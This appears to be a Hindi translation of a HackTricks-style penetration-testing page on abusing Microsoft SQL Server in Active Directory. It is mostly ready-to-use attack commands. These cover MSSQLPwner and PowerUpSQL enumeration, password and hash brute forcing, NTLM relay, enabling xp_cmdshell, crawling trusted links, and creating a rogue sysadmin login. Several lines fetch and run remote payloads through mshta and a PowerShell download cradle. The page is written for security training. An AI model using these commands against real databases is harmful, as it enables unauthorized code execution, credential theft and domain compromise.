# <span class="translation-source-anchor" id="mssql-ad-abuse"></span>MSSQL AD का दुरुपयोग

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="mssql-enumeration--discovery"></span>**MSSQL एन्यूमरेशन / खोज**

### <span class="translation-source-anchor" id="interactive-mode-with-2-depth-level-of-impersonations"></span><span class="translation-source-anchor" id="executing-custom-assembly-on-the-current-server-with-windows-authentication-and-executing-hostname-command"></span><span class="translation-source-anchor" id="executing-custom-assembly-on-the-current-server-with-windows-authentication-and-executing-hostname-command-on-the-srv01-linked-server"></span><span class="translation-source-anchor" id="executing-the-hostname-command-using-stored-procedures-on-the-linked-srv01-server"></span><span class="translation-source-anchor" id="executing-the-hostname-command-using-stored-procedures-on-the-linked-srv01-server-with-sp_oacreate-method"></span><span class="translation-source-anchor" id="issuing-ntlm-relay-attack-on-the-srv01-server"></span><span class="translation-source-anchor" id="issuing-ntlm-relay-attack-on-chain-id-2e9a3696-d8c2-4edd-9bcc-2908414eeb25"></span><span class="translation-source-anchor" id="issuing-ntlm-relay-attack-on-the-local-server-with-custom-command"></span><span class="translation-source-anchor" id="executing-direct-query"></span><span class="translation-source-anchor" id="retrieving-password-from-the-linked-server-dc01"></span><span class="translation-source-anchor" id="execute-code-using-custom-assembly-on-the-linked-server-dc01"></span><span class="translation-source-anchor" id="bruteforce-using-tickets-hashes-and-passwords-against-the-hosts-listed-on-the-hoststxt"></span><span class="translation-source-anchor" id="bruteforce-using-hashes-and-passwords-against-the-hosts-listed-on-the-hoststxt"></span><span class="translation-source-anchor" id="bruteforce-using-tickets-against-the-hosts-listed-on-the-hoststxt"></span><span class="translation-source-anchor" id="bruteforce-using-passwords-against-the-hosts-listed-on-the-hoststxt"></span><span class="translation-source-anchor" id="bruteforce-using-hashes-against-the-hosts-listed-on-the-hoststxt"></span><span class="translation-source-anchor" id="interactive-mode"></span>Python

[MSSQLPwner](https://github.com/ScorpionesLabs/MSSqlPwner) टूल Impacket पर आधारित है। यह Kerberos टिकटों के साथ प्रमाणीकरण और linked-server शृंखलाओं के ज़रिए हमलों का समर्थन करता है।<sup>[[1]](#references)</sup>

<figure><img src="https://raw.githubusercontent.com/ScorpionesLabs/MSSqlPwner/main/assets/interractive.png"></figure>
  
```shell
# Interactive mode
mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth interactive

# Interactive mode with 2 depth level of impersonations

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -max-impersonation-depth 2 interactive

# Executing custom assembly on the current server with windows authentication and executing hostname command

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth custom-asm hostname

# Executing custom assembly on the current server with windows authentication and executing hostname command on the SRV01 linked server

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -link-name SRV01 custom-asm hostname

# Executing the hostname command using stored procedures on the linked SRV01 server

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -link-name SRV01 exec hostname

# Executing the hostname command using stored procedures on the linked SRV01 server with sp_oacreate method

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -link-name SRV01 exec "cmd /c mshta http://192.168.45.250/malicious.hta" -command-execution-method sp_oacreate

# Issuing NTLM relay attack on the SRV01 server

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -link-name SRV01 ntlm-relay 192.168.45.250

# Issuing NTLM relay attack on chain ID 2e9a3696-d8c2-4edd-9bcc-2908414eeb25

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -chain-id 2e9a3696-d8c2-4edd-9bcc-2908414eeb25 ntlm-relay 192.168.45.250

# Issuing NTLM relay attack on the local server with custom command

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth ntlm-relay 192.168.45.250

# Executing direct query

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth direct-query "SELECT CURRENT_USER"

# Retrieving password from the linked server DC01

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -link-server DC01 retrive-password

# Execute code using custom assembly on the linked server DC01

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -link-server DC01 inject-custom-asm SqlInject.dll

# Bruteforce using tickets, hashes, and passwords against the hosts listed on the hosts.txt

mssqlpwner hosts.txt brute -tl tickets.txt -ul users.txt -hl hashes.txt -pl passwords.txt

# Bruteforce using hashes, and passwords against the hosts listed on the hosts.txt

mssqlpwner hosts.txt brute -ul users.txt -hl hashes.txt -pl passwords.txt

# Bruteforce using tickets against the hosts listed on the hosts.txt

mssqlpwner hosts.txt brute -tl tickets.txt -ul users.txt

# Bruteforce using passwords against the hosts listed on the hosts.txt

mssqlpwner hosts.txt brute -ul users.txt -pl passwords.txt

# Bruteforce using hashes against the hosts listed on the hosts.txt

mssqlpwner hosts.txt brute -ul users.txt -hl hashes.txt

```

### <span class="translation-source-anchor" id="enumerating-from-the-network-without-domain-session"></span>डोमेन सत्र के बिना नेटवर्क से गणना करना

```

# Interactive mode

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth interactive

```

---
### PowerShell

PowerShell मॉड्यूल [PowerUpSQL](https://github.com/NetSPI/PowerUpSQL) SQL Server परिवेशों की खोज, ऑडिट और शोषण के लिए फ़ंक्शन प्रदान करता है।<sup>[[2]](#references)</sup>

```bash
Import-Module .\PowerupSQL.psd1
```

### <span class="translation-source-anchor" id="domain-session-के-बिना-नेटवरक-से-enumeration"></span><span class="translation-source-anchor" id="enumerating-from-the-network-without-domain-session-1"></span>डोमेन सेशन के बिना नेटवर्क से गणना करना

```bash
# Get local MSSQL instance (if any)
Get-SQLInstanceLocal
Get-SQLInstanceLocal | Get-SQLServerInfo

#If you don't have an AD account, you can try to find MSSQL instances by scanning via UDP
#First, you will need a list of hosts to scan
Get-Content c:\temp\computers.txt | Get-SQLInstanceScanUDP –Verbose –Threads 10

#If you have some valid credentials and you have discovered valid MSSQL hosts you can try to login into them
#The discovered MSSQL servers must be on the file: C:\temp\instances.txt
Get-SQLInstanceFile -FilePath C:\temp\instances.txt | Get-SQLConnectionTest -Verbose -Username test -Password test
```

### <span class="translation-source-anchor" id="डोमेन-के-अंदर-से-enumeration-करना"></span><span class="translation-source-anchor" id="enumerating-from-inside-the-domain"></span>डोमेन के भीतर से जानकारी जुटाना

```bash
# Get local MSSQL instance (if any)
Get-SQLInstanceLocal
Get-SQLInstanceLocal | Get-SQLServerInfo

#Get info about valid MSQL instances running in domain
#This looks for SPNs that starts with MSSQL (not always is a MSSQL running instance)
Get-SQLInstanceDomain | Get-SQLServerinfo -Verbose

# Try dictionary attack to login
Invoke-SQLAuditWeakLoginPw

# Search SPNs of common software and try the default creds
Get-SQLServerDefaultLoginPw 

#Test connections with each one
Get-SQLInstanceDomain | Get-SQLConnectionTestThreaded -verbose

#Try to connect and obtain info from each MSSQL server (also useful to check connectivity)
Get-SQLInstanceDomain | Get-SQLServerInfo -Verbose

# Get DBs, test connections and get info in one line
Get-SQLInstanceDomain | Get-SQLConnectionTest | ? { $_.Status -eq "Accessible" } | Get-SQLServerInfo
```

## <span class="translation-source-anchor" id="mssql-basic-abuse"></span>MSSQL का बुनियादी दुरुपयोग

### <span class="translation-source-anchor" id="db-access"></span><span class="translation-source-anchor" id="access-db"></span>DB तक पहुँच

```bash
# List databases
Get-SQLInstanceDomain | Get-SQLDatabase

# List tables in a DB you can read
Get-SQLInstanceDomain | Get-SQLTable -DatabaseName DBName

# List columns in a table
Get-SQLInstanceDomain | Get-SQLColumn -DatabaseName DBName -TableName TableName

# Get some sample data from a column in a table (columns username & password in the example)
Get-SQLInstanceDomain | Get-SQLColumnSampleData -Keywords "username,password" -Verbose -SampleSize 10

#Perform a SQL query
Get-SQLQuery -Instance "sql.domain.io,1433" -Query "select @@servername"

#Dump an instance (a lot of CSVs are generated in the current directory)
Invoke-SQLDumpInfo -Verbose -Instance "dcorp-mssql"

# Search keywords in columns trying to access the MSSQL DBs
## This won't use trusted SQL links
Get-SQLInstanceDomain | Get-SQLConnectionTest | ? { $_.Status -eq "Accessible" } | Get-SQLColumnSampleDataThreaded -Keywords "password" -SampleSize 5 | select instance, database, column, sample | ft -autosize
```

### MSSQL RCE

MSSQL होस्ट पर **कमांड निष्पादित करना** भी `xp_cmdshell` के माध्यम से संभव हो सकता है।<sup>[[5]](#references)</sup>

```bash
Invoke-SQLOSCmd -Instance "srv.sub.domain.local,1433" -Command "whoami" -RawResults
# Invoke-SQLOSCmd automatically checks if xp_cmdshell is enable and enables it if necessary
```

इसे मैन्युअल रूप से कैसे करना है, यह जानने के लिए **अगले अनुभाग में उल्लिखित पृष्ठ देखें।**

### <span class="translation-source-anchor" id="mssql-basic-hacking-tricks"></span>MSSQL की बुनियादी हैकिंग तरकीबें


{{#ref}}
../../network-services-pentesting/pentesting-mssql-microsoft-sql-server/
{{#endref}}

## <span class="translation-source-anchor" id="mssql-trusted-links"></span>MSSQL विश्वसनीय लिंक

यदि एक MSSQL instance, linked-server configuration के माध्यम से दूसरे instance पर भरोसा करता है, तो पर्याप्त अनुमतियों वाला उपयोगकर्ता **उस भरोसे के संबंध का उपयोग करके दूसरे instance पर queries चला सकता है**। इन links को श्रृंखला में जोड़ा जा सकता है, जिससे संभावित रूप से ऐसे गलत तरीके से कॉन्फ़िगर किए गए server तक पहुँचा जा सकता है जिस पर उपयोगकर्ता commands चला सके।<sup>[[3]](#references)</sup>

**Databases के बीच के links, forest trusts के पार भी काम करते हैं।**

### <span class="translation-source-anchor" id="powershell-abuse"></span>Powershell का दुरुपयोग

```bash
#Look for MSSQL links from an accessible instance
Get-SQLServerLink -Instance dcorp-mssql -Verbose #Check for DatabaseLinkId > 0

#Crawl trusted links, starting from the given one (the user being used by the MSSQL instance is also specified)
Get-SQLServerLinkCrawl -Instance mssql-srv.domain.local -Verbose

#If you are sysadmin in some trusted link you can enable xp_cmdshell with:
Get-SQLServerLinkCrawl -instance "<INSTANCE1>" -verbose -Query 'EXECUTE(''sp_configure ''''xp_cmdshell'''',1;reconfigure;'') AT "<INSTANCE2>"'

#Execute a query in all linked instances (try to execute commands), output should be in CustomQuery field
Get-SQLServerLinkCrawl -Instance mssql-srv.domain.local -Query "exec master..xp_cmdshell 'whoami'"

#Obtain a shell
Get-SQLServerLinkCrawl -Instance dcorp-mssql  -Query 'exec master..xp_cmdshell "powershell iex (New-Object Net.WebClient).DownloadString(''http://172.16.100.114:8080/pc.ps1'')"'

#Check for possible vulnerabilities on an instance where you have access
Invoke-SQLAudit -Verbose -Instance "dcorp-mssql.dollarcorp.moneycorp.local"

#Try to escalate privileges on an instance
Invoke-SQLEscalatePriv –Verbose –Instance "SQLServer1\Instance1"

#Manual trusted-link query
Get-SQLQuery -Instance "sql.domain.io,1433" -Query "select * from openquery(""sql2.domain.io"", 'select * from information_schema.tables')"
## Enable xp_cmdshell and check it
Get-SQLQuery -Instance "sql.domain.io,1433" -Query 'SELECT * FROM OPENQUERY("sql2.domain.io", ''SELECT * FROM sys.configurations WHERE name = ''''xp_cmdshell'''''');'
Get-SQLQuery -Instance "sql.domain.io,1433" -Query 'EXEC(''sp_configure ''''show advanced options'''', 1; reconfigure;'') AT [sql.rto.external]'
Get-SQLQuery -Instance "sql.domain.io,1433" -Query 'EXEC(''sp_configure ''''xp_cmdshell'''', 1; reconfigure;'') AT [sql.rto.external]'
## If you see the results of @@selectname, it worked
Get-SQLQuery -Instance "sql.rto.local,1433" -Query 'SELECT * FROM OPENQUERY("sql.rto.external", ''select @@servername; exec xp_cmdshell ''''powershell whoami'''''');'
```

इस्तेमाल किया जा सकने वाला एक अन्य टूल है [**SharpSQLPwn**](https://github.com/lefayjey/SharpSQLPwn):<sup>[[6]](#references)</sup>

```bash
SharpSQLPwn.exe /modules:LIC /linkedsql:<fqdn of SQL to exeecute cmd in> /cmd:whoami /impuser:sa
# Cobalt Strike
inject-assembly 4704 ../SharpCollection/SharpSQLPwn.exe /modules:LIC /linkedsql:<fqdn of SQL to exeecute cmd in> /cmd:whoami /impuser:sa
```

### Metasploit

आप Metasploit का उपयोग करके trusted links की जाँच आसानी से कर सकते हैं।

```bash
#Set username, password, windows auth (if using AD), IP...
msf> use exploit/windows/mssql/mssql_linkcrawler
[msf> set DEPLOY true] #Set DEPLOY to true if you want to abuse the privileges to obtain a meterpreter session
```

Metasploit केवल `OPENQUERY()` फ़ंक्शन का दुरुपयोग करने का प्रयास करता है। यदि `OPENQUERY()` के माध्यम से कमांड निष्पादन विफल हो जाए, तो नीचे बताए अनुसार `EXECUTE` विधि को **मैन्युअल रूप से** आज़माएँ।<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="मैनुअल---openquery"></span><span class="translation-source-anchor" id="manual---openquery"></span>मैन्युअल - Openquery()

**Linux** से आप **sqsh** और **mssqlclient.py** की सहायता से MSSQL कंसोल शेल प्राप्त कर सकते हैं।

**Windows** से भी आप लिंक ढूँढ सकते हैं और [**HeidiSQL**](https://www.heidisql.com) जैसे **MSSQL क्लाइंट का उपयोग करके** मैन्युअल रूप से कमांड निष्पादित कर सकते हैं।<sup>[[7]](#references)</sup>

_Windows प्रमाणीकरण का उपयोग करके लॉग इन करें:_

![Metasploit - मैन्युअल - Openquery(): Windows प्रमाणीकरण का उपयोग करके लॉग इन करें](<../../images/image (808).png>)

#### <span class="translation-source-anchor" id="trustable-links-खोजें"></span><span class="translation-source-anchor" id="find-trustable-links"></span>विश्वसनीय लिंक ढूँढें

```sql
select * from master..sysservers;
EXEC sp_linkedservers;
```

![मैन्युअल - Openquery() - भरोसेमंद लिंक खोजें: EXEC sp linkedservers;](<../../images/image (716).png>)

#### <span class="translation-source-anchor" id="विशवसनीय-लिंक-में-queries-execute-करें"></span><span class="translation-source-anchor" id="execute-queries-in-trustable-link"></span>भरोसेमंद लिंक के माध्यम से क्वेरी चलाएँ

लिंक के माध्यम से क्वेरी चलाएँ (उदाहरण: अब सुलभ नए इंस्टेंस में और लिंक खोजें):

```sql
select * from openquery("dcorp-sql1", 'select * from master..sysservers')
```

> [!WARNING]
> ध्यान दें कि दोहरे और एकहरे उद्धरण चिह्न कहाँ उपयोग किए गए हैं; उन्हें उसी तरह उपयोग करना महत्वपूर्ण है।

![विश्वसनीय लिंक खोजें - विश्वसनीय लिंक में क्वेरी चलाएँ: ध्यान दें कि दोहरे और एकहरे उद्धरण चिह्न कहाँ उपयोग किए गए हैं; उन्हें उसी तरह उपयोग करना महत्वपूर्ण है](<../../images/image (643).png>)

आप इन विश्वसनीय-लिंक शृंखलाओं में मैन्युअल रूप से आगे बढ़ सकते हैं।

```sql
# First level RCE
SELECT * FROM OPENQUERY("<computer>", 'select @@servername; exec xp_cmdshell ''powershell -w hidden -enc blah''')

# Second level RCE
SELECT * FROM OPENQUERY("<computer1>", 'select * from openquery("<computer2>", ''select @@servername; exec xp_cmdshell ''''powershell -enc blah'''''')')
```

यदि आप `exec xp_cmdshell` से `OPENQUERY()` तक जैसी कार्रवाइयाँ नहीं कर सकते, तो `EXECUTE` विधि आज़माएँ।

### <span class="translation-source-anchor" id="manual---execute"></span>मैन्युअल - EXECUTE

आप `EXECUTE` का उपयोग करके विश्वसनीय लिंकों का दुरुपयोग भी कर सकते हैं:

```bash
#Create user and give admin privileges
EXECUTE('EXECUTE(''CREATE LOGIN hacker WITH PASSWORD = ''''P@ssword123.'''' '') AT "DOMINIO\SERVER1"') AT "DOMINIO\SERVER2"
EXECUTE('EXECUTE(''sp_addsrvrolemember ''''hacker'''' , ''''sysadmin'''' '') AT "DOMINIO\SERVER1"') AT "DOMINIO\SERVER2"
```

## <span class="translation-source-anchor" id="local-privilege-escalation"></span>स्थानीय विशेषाधिकार वृद्धि

**MSSQL सेवा खाते** के पास अक्सर **`SeImpersonatePrivilege`** उपयोगकर्ता अधिकार होता है, जो खाते को प्रमाणीकरण के बाद किसी क्लाइंट का प्रतिरूपण करने की अनुमति देता है।

कई लेखकों ने ऐसी रणनीति विकसित की है जिसमें किसी SYSTEM सेवा को हमलावर द्वारा बनाई गई नकली या मैन-इन-द-मिडल सेवा से प्रमाणीकरण करने के लिए मजबूर किया जाता है। जब SYSTEM सेवा प्रमाणीकरण करने का प्रयास करती है, तब यह नकली सेवा उसका प्रतिरूपण कर सकती है।

[SweetPotato](https://github.com/CCob/SweetPotato) इनमें से कई तकनीकों को एकत्र करता है और इसे Beacon के `execute-assembly` कमांड के माध्यम से चलाया जा सकता है।<sup>[[8]](#references)</sup>



### <span class="translation-source-anchor" id="sccm-management-point-ntlm-relay-osd-secret-extraction"></span>SCCM मैनेजमेंट पॉइंट NTLM रिले (OSD सीक्रेट निकालना)
देखें कि साइट डेटाबेस से सीधे Network Access Account और Task-Sequence सीक्रेट निकालने के लिए SCCM **मैनेजमेंट पॉइंट्स** की डिफ़ॉल्ट SQL भूमिकाओं का दुरुपयोग कैसे किया जा सकता है:

{{#ref}}
sccm-management-point-relay-sql-policy-secrets.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [ScorpionesLabs – MSSqlPwner](https://github.com/ScorpionesLabs/MSSqlPwner)
- [2] [NetSPI – PowerUpSQL](https://github.com/NetSPI/PowerUpSQL)
- [3] [Microsoft Learn – लिंक किए गए सर्वर (डेटाबेस इंजन)](https://learn.microsoft.com/en-us/sql/relational-databases/linked-servers/linked-servers-database-engine?view=sql-server-ver17)
- [4] [Microsoft Learn – OPENQUERY](https://learn.microsoft.com/en-us/sql/t-sql/functions/openquery-transact-sql?view=sql-server-ver17)
- [5] [Microsoft Learn – xp_cmdshell सर्वर कॉन्फ़िगरेशन विकल्प](https://learn.microsoft.com/en-us/sql/database-engine/configure-windows/xp-cmdshell-server-configuration-option?view=sql-server-ver17)
- [6] [lefayjey – SharpSQLPwn](https://github.com/lefayjey/SharpSQLPwn)
- [7] [HeidiSQL](https://www.heidisql.com)
- [8] [CCob – SweetPotato](https://github.com/CCob/SweetPotato)

{{#include ../../banners/hacktricks-training.md}}
